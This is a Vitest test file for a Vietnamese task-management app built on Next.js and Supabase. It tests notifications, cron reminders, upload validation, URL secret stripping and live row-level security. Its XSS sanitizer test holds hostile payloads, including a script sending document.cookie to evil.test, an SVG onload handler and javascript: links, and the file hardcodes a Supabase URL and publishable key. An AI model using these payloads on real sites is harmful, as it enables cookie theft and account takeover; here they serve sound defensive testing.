import { createClient as createSupabaseJsClient } from '@supabase/supabase-js';
import { NextRequest } from 'next/server';
import { beforeEach, describe, expect, it, vi } from 'vitest';
import { StatefulSupabaseMock } from './helpers/mock-supabase';

let db = new StatefulSupabaseMock();

vi.mock('@/lib/supabase/server', () => ({
  createClient: async () => db.createClientInstance(false),
  createServiceRoleClient: () =>
    process.env.SUPABASE_SERVICE_ROLE_KEY ? db.createClientInstance(true) : null,
}));

const pushDispatchMock = vi.fn();
vi.mock('@/lib/notifications/web-push-server', () => ({
  dispatchWebPushNotifications: (...args: unknown[]) => pushDispatchMock(...args),
}));

import { upsertTaskAction, toggleTaskCompletionAction } from '@/lib/actions/task-actions';
import {
  markAllNotificationsReadAction,
  markNotificationReadAction,
} from '@/lib/actions/notification-actions';
import { GET as runDeadlineCronGET } from '@/app/api/cron/deadline-reminders/route';
import { POST as uploadTaskImagePOST } from '@/app/api/upload/task-image/route';
import {
  POST as savePushSubPOST,
  GET as listPushSubsGET,
} from '@/app/api/push/subscription/route';
import {
  isValidHttpsUrl,
  sanitizeRichTextHtml,
  verifySafeImageBuffer,
} from '@/lib/utils/sanitize';
import { updateSession } from '@/lib/supabase/proxy';
import type { Database } from '@/types/database';

describe('SPEC 26 — Web Push, In-App Notifications & Idempotent Deadline Reminders', () => {
  beforeEach(() => {
    db = new StatefulSupabaseMock();
    pushDispatchMock.mockReset();
    pushDispatchMock.mockResolvedValue({
      configured: true,
      attempted: 1,
      sent: 1,
      failed: 0,
      expiredSubscriptionIds: [],
    });
    process.env.CRON_SECRET = 'super-secret-cron-token-2026-proptit';
    process.env.SUPABASE_SERVICE_ROLE_KEY = 'mock-service-role-key-for-cron-test';
  });

  it('khi có nhiệm vụ mới: chỉ gửi thông báo in-app & Web Push tới đúng người được giao và dọn subscription hết hạn', async () => {
    const admin = db.seedUser({
      email: 'admin@proptit.vn',
      displayName: 'Admin',
      username: 'admin_notif',
      role: 'admin',
      status: 'active',
    });
    const assignedUser = db.seedUser({
      email: 'assigned@proptit.vn',
      displayName: 'Người Nhận',
      username: 'nguoi_nhan',
      role: 'member',
      status: 'active',
    });
    const unassignedUser = db.seedUser({
      email: 'other@proptit.vn',
      displayName: 'Người Không Liên Quan',
      username: 'khong_lien_quan',
      role: 'member',
      status: 'active',
    });

    // Cả 2 thành viên đều đăng ký Web Push trên thiết bị của họ
    db.setSessionUser(assignedUser.id);
    await savePushSubPOST(
      new NextRequest('http://localhost:3000/api/push/subscription', {
        method: 'POST',
        body: JSON.stringify({
          endpoint: 'https://fcm.googleapis.com/fcm/send/assigned-device-1',
          keys: { p256dh: 'p256dh_assigned_valid_key', auth: 'auth_assigned_key' },
          deviceLabel: 'Chrome Android',
        }),
      })
    );

    db.setSessionUser(unassignedUser.id);
    await savePushSubPOST(
      new NextRequest('http://localhost:3000/api/push/subscription', {
        method: 'POST',
        body: JSON.stringify({
          endpoint: 'https://fcm.googleapis.com/fcm/send/unassigned-device-1',
          keys: { p256dh: 'p256dh_unassigned_valid_key', auth: 'auth_unassigned_key' },
          deviceLabel: 'Safari iOS',
        }),
      })
    );

    const assignedSubId = db.pushSubscriptions.find(
      (s) => s.user_id === assignedUser.id
    )!.id;
    pushDispatchMock.mockResolvedValueOnce({
      configured: true,
      attempted: 1,
      sent: 0,
      failed: 1,
      expiredSubscriptionIds: [assignedSubId],
    });

    // Admin xuất bản nhiệm vụ CHỈ giao cho assignedUser
    db.setSessionUser(admin.id);
    const res = await upsertTaskAction({
      title: 'Nộp slide tổng kết quý',
      descriptionHtml: '<p>Gửi trước tối thứ 6</p>',
      deadlineDate: '2027-04-10',
      deadlineTime: '20:00',
      priority: 'high',
      status: 'published',
      isPinned: false,
      assignAll: false,
      selectedGroupIds: [],
      selectedUserIds: [assignedUser.id],
      links: [],
      attachments: [],
    });

    expect(res.ok).toBe(true);

    // Kiểm tra In-app notifications: chỉ assignedUser nhận được, unassignedUser = 0
    const assignedNotifs = db.notifications.filter((n) => n.user_id === assignedUser.id);
    const unassignedNotifs = db.notifications.filter(
      (n) => n.user_id === unassignedUser.id
    );
    expect(assignedNotifs).toHaveLength(1);
    expect(assignedNotifs[0].type).toBe('task_assigned');
    expect(unassignedNotifs).toHaveLength(0);

    // Kiểm tra Web Push: chỉ gọi với endpoint của assignedUser, KHÔNG chứa unassignedUser
    expect(pushDispatchMock).toHaveBeenCalledTimes(1);
    const [targetsArg, payloadArg] = pushDispatchMock.mock.calls[0];
    expect(targetsArg).toHaveLength(1);
    expect(targetsArg[0].endpoint).toBe(
      'https://fcm.googleapis.com/fcm/send/assigned-device-1'
    );
    expect(payloadArg.url).toBe(`/tasks/${res.data!.taskId}`);

    // Subscription trả lỗi 410 Gone đã tự động bị vô hiệu hóa
    expect(
      db.pushSubscriptions.find((s) => s.id === assignedSubId)?.is_active
    ).toBe(false);

    // Kiểm tra đánh dấu đã đọc in-app notification
    db.setSessionUser(assignedUser.id);
    await markNotificationReadAction(assignedNotifs[0].id);
    expect(db.notifications[0].is_read).toBe(true);

    await markAllNotificationsReadAction();
  });

  it('Cron nhắc deadline: không gửi cho người đã hoàn thành và đảm bảo idempotency không gửi trùng', async () => {
    const admin = db.seedUser({
      email: 'admin@proptit.vn',
      displayName: 'Admin',
      username: 'admin_cron',
      role: 'admin',
      status: 'active',
    });
    const incompleteMember = db.seedUser({
      email: 'todo@proptit.vn',
      displayName: 'Chưa Làm',
      username: 'chua_lam',
      role: 'member',
      status: 'active',
    });
    const completedMember = db.seedUser({
      email: 'done@proptit.vn',
      displayName: 'Đã Xong',
      username: 'da_xong',
      role: 'member',
      status: 'active',
    });

    // Cả hai đều bật Web Push
    for (const u of [incompleteMember, completedMember]) {
      db.setSessionUser(u.id);
      await savePushSubPOST(
        new NextRequest('http://localhost:3000/api/push/subscription', {
          method: 'POST',
          body: JSON.stringify({
            endpoint: `https://fcm.googleapis.com/fcm/send/${u.username}`,
            keys: { p256dh: 'valid_p256dh_key_12345', auth: 'valid_auth_123' },
          }),
        })
      );
    }

    // Tạo nhiệm vụ sắp hết hạn sau 2 giờ (nằm trong mốc nhắc 3h)
    const twoHoursLater = new Date(Date.now() + 2 * 60 * 60 * 1000);
    const vnShifted = new Date(twoHoursLater.getTime() + 7 * 60 * 60 * 1000);
    const datePart = vnShifted.toISOString().slice(0, 10);
    const timePart = vnShifted.toISOString().slice(11, 16);

    db.setSessionUser(admin.id);
    const created = await upsertTaskAction({
      title: 'Điền form điểm danh gấp',
      descriptionHtml: '<p>Còn 2 tiếng</p>',
      deadlineDate: datePart,
      deadlineTime: timePart,
      priority: 'urgent',
      status: 'published',
      isPinned: false,
      assignAll: false,
      selectedGroupIds: [],
      selectedUserIds: [incompleteMember.id, completedMember.id],
      links: [],
      attachments: [],
    });
    const taskId = created.data!.taskId;

    // completedMember hoàn thành nhiệm vụ trước khi Cron quét
    db.setSessionUser(completedMember.id);
    const compRes = await toggleTaskCompletionAction(taskId, true);
    expect(compRes.ok).toBe(true);

    pushDispatchMock.mockClear();

    // Lần chạy Cron 1 với CRON_SECRET hợp lệ -> chỉ nhắc incompleteMember, bỏ qua completedMember
    const cronReq1 = new NextRequest(
      'http://localhost:3000/api/cron/deadline-reminders',
      {
        method: 'GET',
        headers: {
          authorization: `Bearer ${process.env.CRON_SECRET}`,
        },
      }
    );
    const cronRes1 = await runDeadlineCronGET(cronReq1);
    const body1 = (await cronRes1.json()) as {
      ok: boolean;
      claimedReminders: number;
      pushSentTotal: number;
    };

    expect(cronRes1.status).toBe(200);
    expect(body1.ok).toBe(true);
    expect(body1.claimedReminders).toBe(1);
    expect(pushDispatchMock).toHaveBeenCalledTimes(1);
    expect(pushDispatchMock.mock.calls[0][0][0].endpoint).toContain('chua_lam');

    // Lần chạy Cron 2 liên tiếp ở cùng mốc 3h -> Idempotency chặn gửi trùng (claimedReminders = 0)
    pushDispatchMock.mockClear();
    const cronReq2 = new NextRequest(
      'http://localhost:3000/api/cron/deadline-reminders',
      {
        method: 'GET',
        headers: {
          authorization: `Bearer ${process.env.CRON_SECRET}`,
        },
      }
    );
    const cronRes2 = await runDeadlineCronGET(cronReq2);
    const body2 = (await cronRes2.json()) as { claimedReminders: number };
    expect(cronRes2.status).toBe(200);
    expect(body2.claimedReminders).toBe(0);
    expect(pushDispatchMock).not.toHaveBeenCalled();
  });
});

describe('SPEC 26 — Security: Direct API Protection, File Upload Magic-Byte Validation, XSS & Live Supabase RLS', () => {
  beforeEach(() => {
    db = new StatefulSupabaseMock();
    process.env.CRON_SECRET = 'super-secret-cron-token-2026-proptit';
  });

  it('chặn truy cập trực tiếp trái phép vào Cron API, Push API và Upload API', async () => {
    // 1. Cron không có secret hoặc sai secret -> 401
    const noSecretRes = await runDeadlineCronGET(
      new NextRequest('http://localhost:3000/api/cron/deadline-reminders')
    );
    expect(noSecretRes.status).toBe(401);

    const wrongSecretRes = await runDeadlineCronGET(
      new NextRequest('http://localhost:3000/api/cron/deadline-reminders', {
        headers: { authorization: 'Bearer wrong-secret-value-12345' },
      })
    );
    expect(wrongSecretRes.status).toBe(401);

    // 2. Push Subscription API khi chưa đăng nhập -> 401
    db.setSessionUser(null);
    const unauthPush = await listPushSubsGET();
    expect(unauthPush.status).toBe(401);

    // 3. Upload ảnh nhiệm vụ khi là Member (không phải Admin) -> 403
    const member = db.seedUser({
      email: 'member@proptit.vn',
      displayName: 'Member',
      username: 'mem_sec',
      role: 'member',
      status: 'active',
    });
    db.setSessionUser(member.id);

    const fd = new FormData();
    fd.set(
      'file',
      new File([new Uint8Array([0x89, 0x50, 0x4e, 0x47])], 'test.png', {
        type: 'image/png',
      })
    );
    fd.set('taskId', '550e8400-e29b-41d4-a716-446655440000');

    const memberUploadRes = await uploadTaskImagePOST(
      new NextRequest('http://localhost:3000/api/upload/task-image', {
        method: 'POST',
        body: fd,
      })
    );
    expect(memberUploadRes.status).toBe(403);
  });

  it('chặn tải lên file nguy hiểm (EXE, SVG XSS, giả mạo MIME, vượt quá 500KB) ở phía Server', async () => {
    const admin = db.seedUser({
      email: 'admin@proptit.vn',
      displayName: 'Admin',
      username: 'admin_upload',
      role: 'admin',
      status: 'active',
    });
    db.setSessionUser(admin.id);

    // 1. File SVG chứa mã độc giả dạng đuôi .png
    const maliciousSvg = new TextEncoder().encode(
      '<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"></svg>'
    );
    expect(verifySafeImageBuffer(maliciousSvg, 'image/png').valid).toBe(false);

    const svgForm = new FormData();
    svgForm.set(
      'file',
      new File([maliciousSvg], 'avatar.png', { type: 'image/png' })
    );
    svgForm.set('taskId', '550e8400-e29b-41d4-a716-446655440000');

    const svgUploadRes = await uploadTaskImagePOST(
      new NextRequest('http://localhost:3000/api/upload/task-image', {
        method: 'POST',
        body: svgForm,
      })
    );
    expect(svgUploadRes.status).toBe(400);

    // 2. File vượt quá 500KB (520KB PNG magic header)
    const oversizedPng = new Uint8Array(520 * 1024);
    oversizedPng.set([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
    const overCheck = verifySafeImageBuffer(oversizedPng, 'image/png');
    expect(overCheck.valid).toBe(false);
    expect(overCheck.error).toContain('500KB');

    // 3. File PNG hợp lệ (< 500KB, đúng chữ ký Magic Bytes) -> Upload thành công vào private bucket & trả về Signed URL
    const validPng = new Uint8Array([
      0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d,
      0x49, 0x48, 0x44, 0x52,
    ]);
    expect(verifySafeImageBuffer(validPng, 'image/png')).toEqual({
      valid: true,
      detectedMime: 'image/png',
    });

    const validForm = new FormData();
    validForm.set(
      'file',
      new File([validPng], 'evidence.png', { type: 'image/png' })
    );
    validForm.set('taskId', '550e8400-e29b-41d4-a716-446655440000');

    const okUploadRes = await uploadTaskImagePOST(
      new NextRequest('http://localhost:3000/api/upload/task-image', {
        method: 'POST',
        body: validForm,
      })
    );
    expect(okUploadRes.status).toBe(200);
    const okJson = (await okUploadRes.json()) as {
      ok: boolean;
      signedUrl: string;
      mimeType: string;
    };
    expect(okJson.ok).toBe(true);
    expect(okJson.mimeType).toBe('image/png');
    expect(okJson.signedUrl).toContain('task-attachments/');
  });

  it('làm sạch XSS trong Rich Text HTML và chỉ chấp nhận liên kết HTTPS an toàn', () => {
    const dirty =
      '<p onclick="steal()">Xin chào <b>cộng đồng</b></p>' +
      '<script>fetch("https://evil.test?c="+document.cookie)</script>' +
      '<img src=x onerror=alert(1) />' +
      '<a href="javascript:alert(1)">Click độc hại</a>' +
      '<a href="https://supabase.com/docs">Tài liệu chính thức</a>';

    const clean = sanitizeRichTextHtml(dirty);
    expect(clean).not.toContain('<script');
    expect(clean).not.toContain('onclick');
    expect(clean).not.toContain('onerror');
    expect(clean).not.toContain('javascript:');
    expect(clean).toContain('<strong>cộng đồng</strong>');
    expect(clean).toContain(
      '<a href="https://supabase.com/docs" target="_blank" rel="noopener noreferrer">Tài liệu chính thức</a>'
    );

    expect(isValidHttpsUrl('https://forms.gle/abc')).toBe(true);
    expect(isValidHttpsUrl('http://insecure.example.com')).toBe(false);
    expect(isValidHttpsUrl('javascript:alert(1)')).toBe(false);
  });

  it('tự động xóa password / bootstrapSecret bị lộ trên URL query string và chuyển hướng 303 sạch sẽ', async () => {
    process.env.NEXT_PUBLIC_SUPABASE_URL = 'https://owzmhzlmubrlvzpdkttt.supabase.co';
    process.env.NEXT_PUBLIC_SUPABASE_ANON_KEY =
      'sb_publishable_dbqlzyCX4x6zlIP5PdeS7g_9qZy7Sal';

    const leakedReq = new NextRequest(
      'http://26.84.160.173:3000/login?email=user%40gmail.com&password=MySecretPassword!1&next=%2Ftasks'
    );
    const res = await updateSession(leakedReq);

    expect(res.status).toBe(303);
    const location = res.headers.get('location') ?? '';
    expect(location).not.toContain('password=');
    expect(location).not.toContain('MySecretPassword');
    expect(location).not.toContain('email=');
    expect(location).toContain('/login?next=%2Ftasks');
  });

  it('xác minh RLS thực tế trên Supabase PostgreSQL chặn truy cập ẩn danh vào mọi bảng nhạy cảm & RPC nội bộ', async () => {
    const supabaseUrl = 'https://owzmhzlmubrlvzpdkttt.supabase.co';
    const publishableKey = 'sb_publishable_dbqlzyCX4x6zlIP5PdeS7g_9qZy7Sal';

    const anonClient = createSupabaseJsClient<Database>(
      supabaseUrl,
      publishableKey,
      {
        auth: { persistSession: false, autoRefreshToken: false },
      }
    );

    // 1. Mọi bảng dữ liệu nội bộ đều thu hồi quyền từ role anon
    const sensitiveTables = [
      'profiles',
      'invite_codes',
      'tasks',
      'task_assignments',
      'push_subscriptions',
      'notifications',
      'audit_logs',
    ] as const;

    for (const tableName of sensitiveTables) {
      const { data, error } = await anonClient.from(tableName).select('*').limit(1);
      expect(error).not.toBeNull();
      expect(data).toBeNull();
    }

    // 2. Các RPC đặc quyền không cho phép anon thực thi
    const { error: syncRpcErr } = await anonClient.rpc('sync_task_assignments', {
      p_task_id: '550e8400-e29b-41d4-a716-446655440000',
    });
    expect(syncRpcErr).not.toBeNull();

    const { error: cronRpcErr } = await anonClient.rpc(
      'claim_due_deadline_reminders'
    );
    expect(cronRpcErr).not.toBeNull();

    // 3. RPC công khai có kiểm soát hoạt động đúng và không rò rỉ dữ liệu cá nhân
    const { data: bootStatus, error: bootErr } = await anonClient.rpc(
      'check_bootstrap_status'
    );
    expect(bootErr).toBeNull();
    expect(bootStatus).toHaveProperty('has_admin');
  });
});
